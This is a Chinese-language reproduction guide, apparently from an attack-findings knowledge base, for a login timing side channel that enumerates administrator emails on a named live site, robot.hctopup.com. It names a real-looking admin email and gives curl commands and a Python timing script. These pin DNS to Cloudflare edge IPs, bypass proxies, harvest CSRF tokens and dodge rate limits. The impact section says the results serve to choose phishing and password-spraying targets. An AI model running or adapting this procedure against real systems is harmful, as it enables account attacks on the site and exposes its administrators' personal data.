# HC Robot 后台 /panel/cli-login 登录时间侧信道 → 管理员邮箱枚举

## 一、结论

`POST https://robot.hctopup.com/panel/cli-login`（Laravel **session guard** 的网页登录，不是 `/api/panel/login` 的 sanctum JSON 面）只在**邮箱逐字精确命中**时才走 bcrypt 口令比对慢路径；邮箱不存在、大小写变体、`+` 别名变体全部提前返回。响应正文与长度三档完全一致（统一「邮箱 用户名或密码错误。」），**唯一判据是响应时间**。

实测（n=40/组，交替采样，2026-11-10）：

| 样本 | median | p10 | p90 |
|---|---|---|---|
| `card_admin@qq.com`（真实管理员） | **1370 ms** | 960 ms | 2184 ms |
| 同域、同长度、不存在邮箱 | **738 ms** | 627 ms | 1017 ms |

900 ms 阈值判别：真实邮箱命中率 **95%**，不存在邮箱误报 **20%**。

机制对照（同一请求形态，只换邮箱）：

| 输入 | 耗时 |
|---|---|
| 精确 `card_admin@qq.com` | 1754 ms |
| 大写 `Card_Admin@qq.com` | 829 ms |
| `+` 别名 `card_admin+probe@qq.com` | 830 ms |

→ 慢路径只在「库中存在且逐字相等」的邮箱上触发，既不是通用网络抖动，也不是「串越长越慢」。

## 二、前置条件

1. **必须绕开系统代理**：mitm 代理会改写连接复用与时序，把毫秒级差分抹平。`requests.Session(trust_env=False)` 或 `curl --noproxy '*'`。
2. **域名解析钉到 Cloudflare 边缘**：源站 A 记录不可路由。本环境可用 `188.114.96.3` / `188.114.97.3`：
   - curl：`--resolve robot.hctopup.com:443:188.114.96.3`
   - python：给 `socket.getaddrinfo` 打补丁，把该 hostname 固定解析到上述 IP。
3. **一个当轮 `_token`（CSRF）**：`GET /panel/cli-login?callback=http://localhost:8080/cb` → `200 / 2302B`，HTML 中 40 字符 `name="_token" value="..."`。页面 `<title>CLI Login - Card SaaS</title>`。
4. **单线程串行 + 同一出口 IP + 同一轮内 cookie/UA 保持一致**。本实例实测 5.4–16.2 req/s 无 429；若出现 `429 / Too Many Attempts.`，降到 ≤1 req/s 并拉长窗口。

## 三、复现步骤

### 0) 形态确认（三发定性，缺一不可）

```bash
BASE=https://robot.hctopup.com
RES='--resolve robot.hctopup.com:443:188.114.96.3'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# a) 取 _token（判据：200 / 2302B，40 字符 _token）
curl -sk $RES -A "$UA" -c cj.txt "$BASE/panel/cli-login?callback=http://localhost:8080/cb" -o login.html
grep -o 'name="_token" value="[^"]*"' login.html

# b) 缺 _token → 419 / 6665B（CSRF 正控：证明表单确实挂 CSRF）
curl -sk $RES -A "$UA" -b cj.txt -X POST "$BASE/panel/cli-login" \
  -d 'email=card_admin@qq.com&password=Zz9!' -o /dev/null -w '%{http_code} %{size_download}\n'

# c) 带 _token + 错口令 → 302 / 586B，跟随 → 200 / 2419B「邮箱 用户名或密码错误。」
curl -sk $RES -A "$UA" -b cj.txt -c cj.txt -L -X POST "$BASE/panel/cli-login" \
  -d "_token=$TOKEN&email=card_admin@qq.com&password=Zz9!" -o body.html -w '%{http_code} %{size_download}\n'
grep -o '邮箱[^<]*' body.html
```

### 1) 交替采样（核心：必须交替，抵消链路漂移）

```python
import socket, statistics, time, requests

HOST = "robot.hctopup.com"
_orig = socket.getaddrinfo
def _pin(host, *a, **kw):
    return _orig("188.114.96.3", *a, **kw) if host == HOST else _orig(host, *a, **kw)
socket.getaddrinfo = _pin

s = requests.Session(); s.trust_env = False
s.headers.update({"User-Agent": "Mozilla/5.0 ... Chrome/131.0.0.0", "Accept": "text/html"})

def post(email, token):
    t0 = time.perf_counter()
    r = s.post("https://robot.hctopup.com/panel/cli-login",
               data={"_token": token, "email": email, "password": "Zz9!"},
               allow_redirects=False, timeout=30)
    return (time.perf_counter() - t0) * 1000.0, r.status_code

real, fake = [], []
for i in range(40):                       # 交替：真→假→真→假
    dt, sc = post("card_admin@qq.com", TOKEN); real.append(dt)   # 若 419 立即重取 _token
    dt, sc = post("qq_admin@qq.com",   TOKEN); fake.append(dt)   # 同域同长度不存在邮箱
    time.sleep(0.05)
print(statistics.median(real), statistics.median(fake))
```

### 2) 判别

- `median(real) - median(fake) >= 600 ms`，且 **p10/p90 不重叠** → 侧信道成立。
- 取 900 ms 作阈值，报告命中率 vs 误报率（本环境 95% vs 20%）。
- **必须补机制对照**：大写变体、`+` 别名应回落到快路径（≈730–830 ms）；否则慢路径可能只是「任意合法格式邮箱」的通用分支，不构成存在性 oracle。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| `302 / 586B` → `200 / 2419B`「邮箱 用户名或密码错误。」 | 走完认证逻辑，可用于计时（三档响应逐字相同） |
| `419 / 6665B` | 缺 `_token`，样本无效（未进认证层） |
| `429` / `Too Many Attempts.` | 被限速，降速重采，勿混入样本 |
| median 差 ≥600ms 且分位不重叠 + 大小写/别名回落 | 存在性 oracle 成立 |
| median 差 <300ms 或分位重叠 | 本判据不成立（可能已加恒定延迟） |

## 五、常见失败原因

1. **走系统/平台代理**：时序被连接池和 mitm 改写，实测直接变假阴性。必须 `trust_env=False` / `--noproxy '*'`。
2. **打错端点**：`/api/panel/login`（sanctum JSON）与 `/panel/cli-login`（web session）不是同一实现。kb#1256 在同一目标实测 `/api/panel/login`「错误口令 vs 不存在邮箱」响应体逐字相同（81B）且时间 median 1093.5 vs 894.5 ms **重叠、无 oracle** —— 不要拿那一结论否定本端点。
3. **未取 `_token`**：全部落 419 页面，等于在测 CSRF 而不是认证。
4. **只测单发或顺序采样**：CF 边缘抖动可达数百 ms，必须交替 + n≥40 + 看中位数与分位。
5. **大小写不敏感存储**：若后端 collation 为 ci，大写变体也会走慢路径，此时只能判「是否存在」不能判「逐字精确」。

## 六、边界与影响

- 只证明 `card_admin@qq.com` 在后台管理员表中**存在**，**不证明口令、不构成登录**。
- 单发不可用，需统计判别（每次判定约 40–80 发、1–2 分钟）；可用于定向确认某个邮箱是否为后台管理员，进而做钓鱼/口令喷洒的目标筛选。
- 若站点统一加随机延迟、改 Argon2 恒定耗时、或对 cli-login 加图形码，本判据失效。

## 七、证伪条件

1. 交替采样 n≥40 后 median 差 <300 ms 或 p10/p90 大幅重叠；
2. 大写变体 / `+` 别名同样落在慢路径（说明不是「精确存在性」）；
3. 缺 `_token` 也能进入认证逻辑（CSRF 未生效，样本语义不同）；
4. 响应头出现 `X-RateLimit-*` 且样本被限速（先解决限速再谈时序）。